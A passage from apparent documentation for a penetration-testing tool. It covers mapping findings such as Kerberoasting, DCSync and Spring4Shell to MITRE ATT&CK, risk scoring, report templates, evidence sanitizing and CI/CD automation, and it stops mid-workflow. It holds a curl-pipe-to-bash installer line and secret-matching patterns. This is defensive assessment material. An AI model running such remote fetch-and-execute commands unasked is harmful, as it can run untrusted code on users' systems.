  Enterprise Matrix Coverage: 47 techniques
  
  INITIAL ACCESS (TA0001):
    T1190 Exploit Public-Facing Application: 3 findings
      - Spring4Shell (CVE-2022-22965)
      - SSRF to metadata
      - BlueKeep RDP
    T1189 Drive-by Compromise: 1 finding
      - DOM XSS on public page
    T1566 Phishing: 1 finding (simulated)
      - Credential harvest via fake login
  
  EXECUTION (TA0002):
    T1059 Command and Scripting Interpreter: 4 findings
      - Lambda RCE via eval()
      - SSTI on template endpoint
      - Deserialization in Java endpoint
      - WebShell upload via file upload
  
  PERSISTENCE (TA0003):
    T1505 Server Software Component: 2 findings
      - Malicious Lambda layer
      - WebShell in uploads directory
    T1098 Account Manipulation: 1 finding
      - IAM CreateUser escalation
  
  PRIVILEGE ESCALATION (TA0004):
    T1068 Exploitation for Privilege Escalation: 5 findings
      - IAM escalation paths (3)
      - Kerberoasting (1)
      - Domain Admin via DCSync (1)
    T1548 Abuse Elevation Control Mechanism: 1 finding
      - Sudo misconfiguration on Linux hosts
  
  DEFENSE EVASION (TA0005):
    T1562 Impair Defenses: 2 findings
      - CloudTrail disabled
      - Windows Defender exclusions
    T1070 Indicator Removal: 1 finding
      - S3 access logs not enabled
  
  CREDENTIAL ACCESS (TA0006):
    T1003 OS Credential Dumping: 2 findings
      - NTDS.dit via BACKUPS share
      - LSASS via Mimikatz (simulated)
    T1558 Steal or Forge Kerberos Tickets: 2 findings
      - Kerberoasting
      - Golden Ticket (KRBTGT age)
  
  DISCOVERY (TA0007):
    T1018 Remote System Discovery: 3 findings
      - Network scan from compromised host
      - AD enumeration via null session
      - Cloud resource enumeration
  
  LATERAL MOVEMENT (TA0008):
    T1021 Remote Services: 4 findings
      - Pass-the-hash (SMB/WinRM/RDP)
      - SSH key reuse
      - DCOM lateral movement
      - Kubernetes pod-to-pod
  
  COLLECTION (TA0009):
    T1005 Data from Local System: 2 findings
      - DB dump via SSRF chain
      - Source code from public S3
  
  EXFILTRATION (TA0010):
    T1041 Exfiltration Over Command Channel: 1 finding
      - OOB DNS exfiltration
  
  IMPACT (TA0040):
    T1485 Data Destruction: 1 finding
      - S3 bucket versioning disabled
      - RDS deletion protection off
```

### Generate ATT&CK Navigator Layer

```bash
enumerator intel mitre --program 1 --db scanner.db \
  --format navigator --output reports/mitre/attack_layer.json
```

Import into https://mitre-attack.github.io/attack-navigator/

---

## 11.6 Risk Scoring & Prioritization

### Calculate Risk Scores

```bash
enumerator intel risk --program 1 --db scanner.db \
  --model "cvss+exploitability+impact+blast_radius"
```

Output:
```
[green]Risk-prioritized findings[/green]
  Top 10 by composite risk score:
  
  1. [9.9] IAM Role "EC2-Instance-Role" - AdministratorAccess
     CVSS: 9.8 | Exploitability: 1.0 | Impact: 10 | Blast: 100%
     Cluster: AWS Identity Crisis
     Path: Internet â†’ SSRF â†’ Metadata â†’ Admin â†’ All resources
  
  2. [9.7] SMB Null Session on DC01 (BACKUPS share RW)
     CVSS: 9.8 | Exploitability: 0.9 | Impact: 10 | Blast: 100%
     Cluster: Windows Domain Compromise
     Path: VPN â†’ Null session â†’ NTDS.dit â†’ Domain Admin
  
  3. [9.5] Spring4Shell on 10.0.1.5:8080
     CVSS: 9.8 | Exploitability: 0.8 | Impact: 9 | Blast: 80%
     Cluster: Web App Injection
     Path: Internet â†’ RCE â†’ SSH pivot â†’ DB creds â†’ Database
  
  4. [9.3] EKS Anonymous cluster-admin
     CVSS: 9.8 | Exploitability: 0.9 | Impact: 9 | Blast: 90%
     Cluster: AWS Identity Crisis
     Path: Internet â†’ K8s API â†’ Privileged pod â†’ Node â†’ Cloud
  
  5. [9.1] S3 Bucket "examplecorp-backups" Public RW
     CVSS: 9.0 | Exploitability: 1.0 | Impact: 9 | Blast: 95%
     Cluster: AWS Identity Crisis
     Path: Internet â†’ Direct S3 access â†’ DB backups, source code
  
  6. [8.9] KRBTGT Password Age > 5 years
     CVSS: 7.5 | Exploitability: 0.7 | Impact: 10 | Blast: 100%
     Cluster: Windows Domain Compromise
     Path: Hash â†’ Golden Ticket â†’ Domain persistence
  
  7. [8.7] Lambda "process-uploads" RCE via eval()
     CVSS: 8.8 | Exploitability: 0.9 | Impact: 8 | Blast: 70%
     Cluster: AWS Identity Crisis
     Path: S3 upload â†’ Lambda trigger â†’ RCE â†’ Metadata â†’ IAM
  
  8. [8.5] SSRF to AWS Metadata Service
     CVSS: 8.6 | Exploitability: 0.8 | Impact: 9 | Blast: 85%
     Cluster: Web App Injection
     Path: /api/fetch â†’ 169.254.169.254 â†’ IAM creds
  
  9. [8.3] BlueKeep on 3 Domain Controllers
     CVSS: 9.8 | Exploitability: 0.6 | Impact: 10 | Blast: 100%
     Cluster: Windows Domain Compromise
     Path: RDP â†’ SYSTEM â†’ Domain compromise
  
  10. [8.1] Kerberoasting 4 Service Accounts
      CVSS: 7.5 | Exploitability: 0.8 | Impact: 8 | Blast: 60%
      Cluster: Windows Domain Compromise
      Path: SPN â†’ Hash â†’ Crack â†’ Service account access
```

---

## 11.7 Differential Analysis (Re-test)

### Compare with Baseline

```bash
# After remediation, re-scan and compare
enumerator intel diff \
  --baseline reports/baseline_20240101.json \
  --current reports/current_20240115.json \
  --program 1 --db scanner.db
```

Output:
```
[green]Differential analysis[/green]
  Baseline: 2024-01-01 (187 findings)
  Current:  2024-01-15 (142 findings)
  
  RESOLVED (45):
    - Spring4Shell patched (Tomcat 9.0.73)
    - S3 backups bucket private + encrypted
    - EKS endpoint private + auth enabled
    - Lambda eval() removed
    - 12 Kerberoastable accounts rotated
    - BlueKeep patched on DCs
  
  NEW (12):
    - New subdomain: api.v2.examplecorp.com (unscanned)
    - New Lambda: process-webhooks (wildcard perms)
    - 3 new IAM users (onboarding)
    - S3 bucket "analytics-export" public
  
  REGRESSED (3):
    - S3 bucket "logs-archive" made public again
    - IAM user "ci-cd" given AdminAccess (was PowerUser)
    - Security group "sg-web" opened to 0.0.0.0/0 on 22
  
  NET CHANGE: -45 findings (-24%)
  RISK REDUCTION: 67% (composite score 8.2 â†’ 4.1)
```

---

## 11.8 Executive Risk Narrative

### Generate Executive Summary

```bash
enumerator intel executive --program 1 --db scanner.db \
  --template executive_summary.md \
  --output reports/executive_summary.md
```

Template (`executive_summary.md`):
```markdown
# Executive Security Assessment Summary
## {{program_name}} - {{date}}

### Overall Risk Rating: {{overall_rating}}

### Key Findings
{{#each critical_clusters}}
- **{{name}}**: {{count}} findings ({{risk_score}}/10)
  {{#each findings}}
  - {{title}} ({{severity}})
  {{/each}}
{{/each}}

### Attack Scenario: {{top_attack_path.name}}
**Likelihood**: {{top_attack_path.likelihood}} | **Impact**: {{top_attack_path.impact}}
{{top_attack_path.description}}

### Business Impact
- **Data at Risk**: {{data_at_risk}} records (PII, financial, IP)
- **Compliance Gaps**: {{compliance_gaps}}
- **Operational Risk**: {{operational_risk}}

### Recommended Investment
1. **Immediate (0-30 days)**: ${{immediate_cost}} - {{immediate_items}}
2. **Short-term (30-90 days)**: ${{shortterm_cost}} - {{shortterm_items}}
3. **Strategic (90+ days)**: ${{strategic_cost}} - {{strategic_items}}

### Security Maturity
- **Current**: {{current_level}}/5
- **Target**: {{target_level}}/5
- **Gap Areas**: {{gap_areas}}
```

---

## 11.9 Complete Intelligence Workflow

```bash
#!/bin/bash
# intelligence_correlation.sh

PROGRAM=1
DB=scanner.db

echo "[+] Building asset graph..."
enumerator graph build --program $PROGRAM --db $DB

echo "[+] Defining crown jewels..."
enumerator intel crown-jewel define --name "Production Database" --assets "10.0.20.10,prod-db" --program $PROGRAM --db $DB
enumerator intel crown-jewel define --name "Domain Controllers" --assets "10.0.1.50,10.0.1.51,10.0.1.52" --program $PROGRAM --db $DB
enumerator intel crown-jewel define --name "Source Code" --assets "github,gitlab" --program $PROGRAM --db $DB

echo "[+] Computing attack paths..."
enumerator graph paths --source "Internet" --target "Crown Jewel: Production Database" --max-depth 6 --program $PROGRAM --db $DB
enumerator graph paths --source "Internet" --target "Crown Jewel: Domain Controllers" --max-depth 6 --program $PROGRAM --db $DB
enumerator graph paths --source "Lambda: process-uploads" --target "Crown Jewel: Production Database" --program $PROGRAM --db $DB

echo "[+] Clustering findings..."
enumerator intel cluster --program $PROGRAM --db $DB

echo "[+] MITRE ATT&CK mapping..."
enumerator intel mitre --program $PROGRAM --db $DB --format matrix
enumerator intel mitre --program $PROGRAM --db $DB --format navigator --output reports/mitre/attack_layer.json

echo "[+] Risk scoring..."
enumerator intel risk --program $PROGRAM --db $DB

echo "[+] Executive summary..."
enumerator intel executive --program $PROGRAM --db $DB --output reports/executive_summary.md

echo "[+] Export graphs..."
enumerator graph export --format graphml --output reports/graphs/asset_graph.graphml
```

---

## 11.10 Pro Tips & Gotchas

> **âš¡ Pro Tip**: Define crown jewels **early** (Day 1) with stakeholder input.

> **âš¡ Pro Tip**: Attack paths **require graph DB** - ensure `graph build` runs first.

> **âš¡ Pro Tip**: MITRE mapping **helps communicate** with blue team / SOC.

> **âš ï¸ Gotcha**: Graph paths **can explode** combinatorially. Use `--max-depth 6`.

> **âš ï¸ Gotcha**: Risk scoring **needs context** - adjust weights for your org.

> **âš ï¸ Gotcha**: Differential analysis **requires baseline** - save first scan!

> **âš ï¸ Gotcha**: Clusters **may overlap** - same finding in multiple clusters.

> **ðŸ”— Handoff**: Chapter 12 (Findings) consumes:
> - Attack paths â†’ finding context (exploit chain)
> - Clusters â†’ finding grouping in report
> - MITRE tags â†’ finding metadata
> - Risk scores â†’ finding prioritization
> - Executive narrative â†’ report introduction
> - Crown jewel paths â†’ critical finding evidence


---

# Chapter 12: Finding Management & Reporting

## Phase Overview

- **When**: Day 9-11 - After intelligence correlation (Chapter 11)
- **Prerequisites**: All findings validated, risk scored, clustered
- **Time**: 4-12 hours (writing + review)
- **Deliverables**:
  - Technical findings report (detailed)
  - Executive summary (1-2 pages)
  - Remediation tracker (CSV/Jira/GitHub)
  - Evidence package (screenshots, HAR, logs)
  - Presentation slides (optional)

> **ðŸ”— Handoff**: Consumes Chapter 11 (risk scores, clusters, attack paths, MITRE). Feeds Chapter 13 (automation for retest).

---

## 12.1 Finding Management Quick Reference

| Task | Command | Purpose |
|------|---------|---------|
| List findings | `findings list` | Filter, sort, export |
| Get finding detail | `findings show` | Full evidence |
| Update status | `findings update` | Workflow: newâ†’triagedâ†’confirmedâ†’reported |
| Add evidence | `findings evidence` | Attach screenshots, logs |
| Bulk operations | `findings bulk` | Batch updates |
| Export report | `reports generate` | Technical/executive |
| Create tracker | `reports tracker` | Remediation spreadsheet |

---

## 12.2 Finding Lifecycle Workflow

### Finding States

```
NEW â†’ TRIAGED â†’ CONFIRMED â†’ REPORTED â†’ REMEDIATED â†’ VERIFIED â†’ CLOSED
  â†“        â†“          â†“           â†“           â†“          â†“
       FALSE_POSITIVE                    WONT_FIX    REOPENED
       DUPLICATE
```

### List & Filter Findings

```bash
# All findings for program
enumerator findings list --program 1 --db scanner.db

# Filter by severity
enumerator findings list --program 1 --severity critical,high --db scanner.db

# Filter by category
enumerator findings list --program 1 --category auth,authz,api-bola --db scanner.db

# Filter by status
enumerator findings list --program 1 --status new,triaged --db scanner.db

# Filter by cluster (from Chapter 11)
enumerator findings list --program 1 --cluster "AWS Identity Crisis" --db scanner.db

# Export for reporting
enumerator findings list --program 1 --format json --output reports/findings_all.json
enumerator findings list --program 1 --format csv --output reports/findings_tracker.csv
```

### Show Finding Detail

```bash
enumerator findings show --id 42 --program 1 --db scanner.db
```

Output:
```
[green]Finding #42[/green]
  ID: 42
  Program: 1 (ExampleCorp)
  Title: IAM Role "EC2-Instance-Role" has AdministratorAccess
  Category: cloud-native
  Severity: CRITICAL
  Status: CONFIRMED
  CVSS: 9.8 (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H)
  CWE: CWE-269 (Improper Privilege Management)
  MITRE: T1068 (Exploitation for Privilege Escalation)
  
  Risk Score: 9.9/10 (Composite)
  Cluster: AWS Identity Crisis
  Attack Path: Internet â†’ SSRF â†’ Metadata â†’ Admin â†’ All resources
  
  Description:
    The IAM role "EC2-Instance-Role" is attached to 47 EC2 instances
    and has the AWS managed policy "AdministratorAccess" (arn:aws:iam::aws:policy/AdministratorAccess).
    This grants full administrative access to all AWS resources in the account.
  
  Evidence:
    - AWS CLI output: enumerator evidence show --id ev_abc123
    - Screenshot: reports/screenshots/iam_admin_role.png
    - Attack path: reports/graphs/path_to_db_via_iam.json
  
  Affected Assets:
    - 47 EC2 instances (list in evidence)
    - All S3 buckets (234)
    - All RDS instances (12)
    - All Lambda functions (34)
    - All IAM users/roles (156)
  
  Remediation:
    1. Create least-privilege policies per application
    2. Implement permission boundaries
    3. Use IAM Access Analyzer to validate
    4. Rotate credentials after policy change
  
  References:
    - AWS: https://docs.aws.amazon.com/IAM/latest/UserGuide/access_policies.html
    - CIS AWS 1.4.1
  
  Workflow:
    Created: 2024-01-15 10:23:45 (auto: cloud-native scan)
    Triaged: 2024-01-15 14:30:12 (analyst: j.smith)
    Confirmed: 2024-01-15 15:45:33 (lead: m.wilson)
    Reported: 2024-01-16 09:00:00
```

### Update Finding Status

```bash
# Single finding
enumerator findings update --id 42 --status confirmed --program 1 --db scanner.db

# Bulk update
enumerator findings bulk --program 1 --db scanner.db \
  --filter 'status="new" AND severity="critical"' \
  --set-status triaged \
  --assignee "j.smith"
```

### Add Evidence

```bash
# Attach screenshot
enumerator findings evidence --id 42 --type screenshot \
  --file reports/screenshots/iam_admin_role.png \
  --description "IAM console showing AdministratorAccess on EC2-Instance-Role" \
  --program 1 --db scanner.db

# Attach HAR
enumerator findings evidence --id 42 --type har \
  --file reports/har/ssrf_metadata.har \
  --description "SSRF to metadata service returning IAM credentials" \
  --program 1 --db scanner.db

# Attach log
enumerator findings evidence --id 42 --type log \
  --file reports/logs/cloudtrail_admin_access.json \
  --description "CloudTrail showing AdministratorAccess usage" \
  --program 1 --db scanner.db
```

---

## 12.3 Validation & Verification

### Re-verify Before Reporting

```bash
# Validate all reported findings
enumerator validate report --report reports/findings_reported.json \
  --config scanner/configs/examplecorp.yaml --repeats 3
```

Output:
```
[green]Validation complete[/green]
  Validated: 47 findings
  STABLE (confirmed 3/3): 42
  CHANGED (was critical, now medium): 3
    - Finding 15: S3 bucket now private (was public)
    - Finding 28: BlueKeep patched (was vulnerable)
    - Finding 33: Lambda eval() removed (code updated)
  FALSE_POSITIVE (0/3 confirmed): 2
    - Finding 7: CSP bypass not reproducible
    - Finding 21: Prototype pollution gadget not present
  
  Recommendation: Update status of CHANGED/FALSE_POSITIVE before report
```

---

## 12.4 Report Generation

### Technical Findings Report

```bash
enumerator reports generate --program 1 --db scanner.db \
  --type technical \
  --template technical_report.md \
  --output reports/technical_report.md
```

Template (`technical_report.md`):
```markdown
# Technical Security Assessment Report
## {{program_name}} - {{date_range}}

### Engagement Overview
- **Program**: {{program_name}}
- **Scope**: {{scope_description}}
- **Dates**: {{start_date}} to {{end_date}}
- **Assessors**: {{assessors}}
- **Methodology**: {{methodology}}

### Executive Summary
{{executive_summary}}

### Findings Summary
| Severity | Count |
|----------|-------|
| CRITICAL | {{critical_count}} |
| HIGH     | {{high_count}} |
| MEDIUM   | {{medium_count}} |
| LOW      | {{low_count}} |
| INFO     | {{info_count}} |
| **Total** | **{{total_count}}** |

### Detailed Findings

{{#each findings}}
#### {{id}}: {{title}} [{{severity}}]

**Category**: {{category}}  
**CVSS**: {{cvss}} ({{cvss_vector}})  
**CWE**: {{cwe}}  
**MITRE ATT&CK**: {{mitre}}  
**Risk Score**: {{risk_score}}/10  
**Cluster**: {{cluster}}  
**Status**: {{status}}  
**Assets**: {{assets}}

**Description**:
{{description}}

**Evidence**:
{{#each evidence}}
- {{type}}: {{description}} ({{file}})
{{/each}}

**Attack Path**:
{{attack_path}}

**Remediation**:
{{remediation}}

**References**:
{{#each references}}
- {{.}}
{{/each}}

---
{{/each}}

### Appendices
- Appendix A: Methodology Details
- Appendix B: Tool Versions & Configurations
- Appendix C: Scope Validation
- Appendix D: Evidence Index
```

### Executive Summary Report

```bash
enumerator reports generate --program 1 --db scanner.db \
  --type executive \
  --template executive_summary.md \
  --output reports/executive_summary.md
```

### Remediation Tracker

```bash
enumerator reports tracker --program 1 --db scanner.db \
  --format xlsx \
  --output reports/remediation_tracker.xlsx
```

Output columns:
| ID | Title | Severity | Category | Asset | Status | Owner | Due Date | Remediation | Validation |
|----|-------|----------|----------|-------|--------|-------|----------|-------------|------------|

### Custom Reports

```bash
# Findings by category
enumerator reports generate --program 1 --db scanner.db \
  --type custom \
  --query 'category="cloud-native"' \
  --output reports/cloud_findings.md

# Attack path report
enumerator reports generate --program 1 --db scanner.db \
  --type attack-paths \
  --output reports/attack_paths.md

# MITRE coverage report
enumerator reports generate --program 1 --db scanner.db \
  --type mitre \
  --output reports/mitre_coverage.md
```

---

## 12.5 Evidence Package

### Collect All Evidence

```bash
enumerator findings evidence-package --program 1 --db scanner.db \
  --output reports/evidence_package/
```

Structure:
```
evidence_package/
â”œâ”€â”€ findings_index.csv
â”œâ”€â”€ screenshots/
â”‚   â”œâ”€â”€ finding_001_xss.png
â”‚   â”œâ”€â”€ finding_002_sqli.png
â”‚   â””â”€â”€ ...
â”œâ”€â”€ har/
â”‚   â”œâ”€â”€ finding_003_ssrf.har
â”‚   â””â”€â”€ ...
â”œâ”€â”€ logs/
â”‚   â”œâ”€â”€ finding_004_cloudtrail.json
â”‚   â””â”€â”€ ...
â”œâ”€â”€ configs/
â”‚   â”œâ”€â”€ finding_005_iam_policy.json
â”‚   â””â”€â”€ ...
â”œâ”€â”€ attack_paths/
â”‚   â”œâ”€â”€ path_to_db.json
â”‚   â””â”€â”€ ...
â””â”€â”€ validation/
    â”œâ”€â”€ validation_report.json
    â””â”€â”€ ...
```

### Sanitize Evidence

```bash
# Remove secrets from evidence before sharing
enumerator findings sanitize --input reports/evidence_package/ \
  --output reports/evidence_package_sanitized/ \
  --patterns "AKIA.*,eyJ.*,password,secret,token"
```

---

## 12.6 Presentation Generation

### Generate Slides

```bash
enumerator reports slides --program 1 --db scanner.db \
  --template presentation.md \
  --output reports/presentation.md
```

Convert to PowerPoint:
```bash
pandoc reports/presentation.md -o reports/presentation.pptx \
  --reference-doc=templates/reference.pptx
```

Slide template (`presentation.md`):
```markdown
# Security Assessment: {{program_name}}
## {{date}} | {{assessors}}

---

### Agenda
1. Engagement Overview
2. Key Findings
3. Attack Scenarios
4. Risk Analysis
5. Remediation Roadmap
6. Q&A

---

### Engagement Overview
- **Scope**: {{scope}}
- **Duration**: {{duration}}
- **Team**: {{team}}
- **Methodology**: {{methodology}}

---

### Key Findings Summary
| Severity | Count | Trend |
|----------|-------|-------|
| CRITICAL | {{critical}} | {{critical_trend}} |
| HIGH     | {{high}}     | {{high_trend}}     |
| MEDIUM   | {{medium}}   | {{medium_trend}}   |
| LOW      | {{low}}      | {{low_trend}}      |

---

### Top 3 Attack Scenarios
{{#each top_paths}}
#### {{@index + 1}}. {{name}} (Risk: {{risk}}/10)
{{description}}

**Path**: {{path_visual}}
{{/each}}

---

### Risk Heatmap
![Risk Heatmap](risk_heatmap.png)

---

### Remediation Roadmap
| Phase | Timeline | Focus | Investment |
|-------|----------|-------|------------|
| Immediate | 0-30 days | {{immediate_focus}} | ${{immediate_cost}} |
| Short-term | 30-90 days | {{shortterm_focus}} | ${{shortterm_cost}} |
| Strategic | 90+ days | {{strategic_focus}} | ${{strategic_cost}} |

---

### Security Maturity
**Current**: {{current}}/5 â†’ **Target**: {{target}}/5

![Maturity Radar](maturity_radar.png)

---

### Next Steps
1. Review findings with engineering
2. Prioritize remediation
3. Schedule retest
4. Continuous monitoring setup

---

### Contact
{{lead_assessor}} | {{email}} | {{phone}}
```

---

## 12.7 Integration with Ticketing Systems

### Create Jira Tickets

```bash
enumerator findings sync --program 1 --db scanner.db \
  --target jira \
  --project SEC \
  --status-field "Security Status" \
  --mapping '{"critical": "P1", "high": "P2", "medium": "P3", "low": "P4"}'
```

### Create GitHub Issues

```bash
enumerator findings sync --program 1 --db scanner.db \
  --target github \
  --repo examplecorp/security-tracking \
  --labels "security,{{category}},{{severity}}" \
  --assignee "@security-team"
```

### Sync Status Back

```bash
# When tickets updated externally
enumerator findings sync --program 1 --db scanner.db \
  --target jira \
  --direction pull \
  --status-field "Security Status"
```

---

## 12.8 Complete Reporting Workflow

```bash
#!/bin/bash
# reporting_workflow.sh

PROGRAM=1
DB=scanner.db

echo "[+] Validating all reported findings..."
enumerator validate report --report reports/findings_reported.json \
  --config scanner/configs/examplecorp.yaml --repeats 3

echo "[+] Updating finding statuses based on validation..."
# Manual step: review validation output, update statuses

echo "[+] Generating technical report..."
enumerator reports generate --program $PROGRAM --db $DB \
  --type technical --output reports/technical_report.md

echo "[+] Generating executive summary..."
enumerator reports generate --program $PROGRAM --db $DB \
  --type executive --output reports/executive_summary.md

echo "[+] Generating remediation tracker..."
enumerator reports tracker --program $PROGRAM --db $DB \
  --format xlsx --output reports/remediation_tracker.xlsx

echo "[+] Collecting evidence package..."
enumerator findings evidence-package --program $PROGRAM --db $DB \
  --output reports/evidence_package/

echo "[+] Sanitizing evidence..."
enumerator findings sanitize --input reports/evidence_package/ \
  --output reports/evidence_package_sanitized/

echo "[+] Generating presentation..."
enumerator reports slides --program $PROGRAM --db $DB \
  --output reports/presentation.md
pandoc reports/presentation.md -o reports/presentation.pptx

echo "[+] Syncing to Jira..."
enumerator findings sync --program $PROGRAM --db $DB \
  --target jira --project SEC

echo "[+] Done. Reports in reports/"
```

---

## 12.9 Pro Tips & Gotchas

> **âš¡ Pro Tip**: Validate **before** generating reports. False positives damage credibility.

> **âš¡ Pro Tip**: Use clusters (Chapter 11) to **group findings** in report for readability.

> **âš¡ Pro Tip**: Evidence package **must be sanitized** - tokens, passwords in HAR/logs.

> **âš ï¸ Gotcha**: Report templates **use Jinja2** - escape `{{ }}` in markdown code blocks.

> **âš ï¸ Gotcha**: Jira/GitHub sync **requires API tokens** with appropriate permissions.

> **âš ï¸ Gotcha**: Tracker due dates **should be realistic** - coordinate with engineering.

> **âš ï¸ Gotcha**: Presentation **keep to 10-15 slides** for executive attention span.

> **âš ï¸ Gotcha**: Status sync **is bidirectional** - external updates can overwrite local.

> **ðŸ”— Handoff**: Chapter 13 (Automation) consumes:
> - Remediation tracker â†’ retest automation targets
> - Finding IDs â†’ regression test cases
> - Evidence package â†’ automated validation scripts
> - Jira/GitHub integration â†’ CI/CD gate checks


---

# Chapter 13: Automation & Distributed Operations

## Phase Overview

- **When**: Ongoing - After initial assessment (Chapter 12), continuous
- **Prerequisites**: Baseline assessment complete, findings tracked, CI/CD access
- **Time**: Initial setup 4-8 hours, then continuous
- **Deliverables**:
  - Automated regression testing pipeline
  - Distributed scanning architecture
  - Continuous monitoring alerts
  - CI/CD security gates
  - Scheduled re-assessment workflows
  - Multi-team collaboration workflows

> **ðŸ”— Handoff**: Consumes Chapter 12 (remediation tracker, Jira/GitHub sync). Enables continuous security posture.

---

## 13.1 Automation Quick Reference

| Task | Command | Use Case |
|------|---------|----------|
| Create task | `tasks create` | Reusable scan configs |
| Execute task | `tasks execute` | Run automated workflow |
| Schedule task | `tasks schedule` | Cron-like scheduling |
| Distributed scan | `distributed` | Multi-worker scanning |
| CI/CD gate | `ci gate` | Pipeline integration |
| Monitor | `monitor` | Continuous alerting |
| Webhook | `webhook` | Event-driven automation |

---

## 13.2 Task System - Reusable Workflows

### Create Regression Test Task

```bash
enumerator tasks create --name "regression-full" \
  --type security-scan \
  --program 1 \
  --config '{
    "phases": [
      {"name": "recon", "commands": ["passive all", "active all"]},
      {"name": "webmap", "commands": ["crawl all", "js all", "api all"]},
      {"name": "vuln", "commands": ["security all", "vuln scan", "params test"]},
      {"name": "client", "commands": ["clientside scan"]},
      {"name": "browser", "commands": ["browser scan"]},
      {"name": "cloud", "commands": ["cloud aws", "cloud azure", "cloud gcp"]},
      {"name": "intel", "commands": ["graph build", "graph paths", "intel cluster", "intel mitre"]}
    ],
    "validation": {"repeats": 2},
    "reporting": {"types": ["technical", "executive", "tracker"]}
  }' \
  --db scanner.db
```

### Execute Task

```bash
# Run full regression
enumerator tasks execute --id regression-full --db scanner.db

# Run specific phase
enumerator tasks execute --id regression-full --phase vuln --db scanner.db

# With custom parameters
enumerator tasks execute --id regression-full \
  --params '{"target": "staging.examplecorp.com", "auth_profile": "staging_sso"}' \
  --db scanner.db
```

### Schedule Recurring Tasks

```bash
# Weekly full scan (Sunday 2 AM)
enumerator tasks schedule --id regression-full \
  --cron "0 2 * * 0" \
  --db scanner.db

# Daily quick scan (critical paths only)
enumerator tasks create --name "regression-quick" \
  --type security-scan \
  --config '{"phases": [{"name": "critical", "commands": ["security auth,authz,api-bola,ssrf-metadata", "vuln scan", "graph paths --source Internet --target Crown Jewel"]}]}' \
  --db scanner.db

enumerator tasks schedule --id regression-quick \
  --cron "0 6 * * *" \
  --db scanner.db
```

### Task with Conditional Logic

```bash
enumerator tasks create --name "smart-regression" \
  --type conditional \
  --config '{
    "conditions": [
      {"if": "new_assets > 10", "then": "full_scan"},
      {"if": "critical_findings > 0", "then": "alert_and_full_scan"},
      {"if": "code_changes > 0", "then": "incremental_scan"},
      {"else": "quick_scan"}
    ],
    "actions": {
      "full_scan": {"task": "regression-full"},
      "incremental_scan": {"task": "regression-incremental"},
      "quick_scan": {"task": "regression-quick"},
      "alert_and_full_scan": {"task": "regression-full", "notify": ["slack:#security-alerts", "email:security@corp.com"]}
    }
  }' \
  --db scanner.db
```

---

## 13.3 Distributed Scanning Architecture

### Worker Pool Setup

```bash
# Register workers (run on each worker machine)
enumerator distributed worker register \
  --coordinator https://enum-coordinator.corp.com \
  --token WORKER_TOKEN_1 \
  --capabilities "passive,active,web,browser,cloud,network" \
  --max-concurrent 5

# Check worker status
enumerator distributed worker list --coordinator https://enum-coordinator.corp.com
```

Output:
```
[green]Worker pool[/green]
  Workers: 8
  
  worker-01 (us-east-1): IDLE, caps: passive,active,web,cloud (max 5)
  worker-02 (us-east-1): BUSY (regression-full), caps: passive,active,web,browser,cloud (max 5)
  worker-03 (eu-west-1): IDLE, caps: passive,active,network,cloud (max 3)
  worker-04 (ap-southeast-1): IDLE, caps: passive,active,web,cloud (max 4)
  worker-05 (on-prem-dc1): IDLE, caps: network,smb,ad (max 2)
  worker-06 (on-prem-dc2): IDLE, caps: network,smb,ad (max 2)
  worker-07 (browser-pool-1): IDLE, caps: browser (max 10)
  worker-08 (browser-pool-2): IDLE, caps: browser (max 10)
```

### Distributed Scan Execution

```bash
# Submit distributed scan
enumerator distributed scan submit \
  --program 1 \
  --targets "10.0.0.0/16,app.examplecorp.com,api.examplecorp.com" \
  --phases "passive,active,web,vuln,browser,cloud,network" \
  --priority high \
  --coordinator https://enum-coordinator.corp.com
```

### Monitor Distributed Scan

```bash
enumerator distributed scan status --id scan_abc123 --coordinator https://enum-coordinator.corp.com
```

Output:
```
[green]Distributed scan status[/green]
  Scan ID: scan_abc123
  Status: RUNNING (45% complete)
  Started: 2024-01-15 10:00:00
  ETA: 2024-01-15 12:30:00
  
  Phase progress:
    passive:     â–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆ 100% (worker-01, worker-03, worker-04)
    active:      â–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆ 100% (worker-01, worker-05, worker-06)
    web:         â–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆ  90%  (worker-02, worker-07, worker-08)
    vuln:        â–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆ     55%  (worker-01, worker-02, worker-03, worker-04)
    browser:     â–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆ       40%  (worker-07, worker-08)
    cloud:       â–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆ 100% (worker-02)
    network:     â–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆâ–ˆ 100% (worker-05, worker-06)
    intel:       â–‘â–‘â–‘â–‘â–‘â–‘â–‘â–‘â–‘â–‘     0%   (pending)
  
  Findings so far: 127 (12 critical, 23 high)
  Workers active: 6/8
```

---

## 13.4 CI/CD Integration

### GitHub Actions Security Gate

```yaml
# .github/workflows/security-gate.yml
name: Security Gate
on:
  pull_request:
    branches: [main, develop]
  push:
    branches: [main]

jobs:
  security-gate:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      
      - name: Install Enumerator
        run: |
          curl -sSL https://get.enumerator.io | bash
          export PATH=$HOME/.enumerator/bin:$PATH
      
      - name: Configure credentials
        env:
          ENUMERATOR_DB: ${{ secrets.ENUMERATOR_DB }}
          AUTH_PROFILE: ${{ secrets.AUTH_PROFILE }}
        run: |
          enumerator config db set --path $ENUMERATOR_DB
          enumerator config auth import --profile $AUTH_PROFILE
      
      - name: Run incremental security scan
        id: scan
        run: |
          enumerator tasks execute --id regression-incremental \
            --params '{"target": "${{ env.STAGING_URL }}", "commit": "${{ github.sha }}"}' \
            --db $ENUMERATOR_DB \
            --output-format json > scan_results.json
      
      - name: Check for new critical findings
        run: |
          CRITICAL=$(jq '.findings | map(select(.severity=="critical" and .status!="false_positive")) | length' scan_results.json)
          if [ "$CRITICAL" -gt 0 ]; then
            echo "::error::Found $CRITICAL new critical findings"
            exit 1
          fi
      
      - name: Check for regressions
        run: |
